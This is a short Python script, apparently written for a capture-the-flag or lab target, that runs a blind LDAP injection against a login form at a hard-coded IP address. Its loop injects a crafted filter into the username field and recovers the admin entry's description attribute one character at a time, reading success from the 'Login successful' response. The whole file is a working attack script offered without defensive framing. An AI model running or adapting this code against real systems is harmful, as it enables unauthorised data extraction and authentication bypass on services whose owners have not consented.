import requests, string, sys

def send(payload):
    cookies = {
        'PHPSESSID': 'vd9nldvk0c0u4a3n0jlbur0v2r',
    }

    headers = {
        'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:153.0) Gecko/20100101 Firefox/153.0',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.9',
        # 'Accept-Encoding': 'gzip, deflate',
        'Content-Type': 'application/x-www-form-urlencoded',
        'Origin': 'http://154.57.164.81:35618',
        'Connection': 'keep-alive',
        'Referer': 'http://154.57.164.81:35618/index.php',
        # 'Cookie': 'PHPSESSID=vd9nldvk0c0u4a3n0jlbur0v2r',
        'Upgrade-Insecure-Requests': '1',
        'Priority': 'u=0, i'
    }

    data = f'username={requests.utils.quote(payload)}&password=test%29'
    response = requests.post('http://154.57.164.81:35618/index.php', cookies=cookies, headers=headers, data=data)
    return 'Login successful' in response.text

description = ''
while True:
    for it in string.printable:
        if send(f'admin)(|(description={description + it}*'):
            description += it
            print(it, end = '')
            sys.stdout.flush()
            break
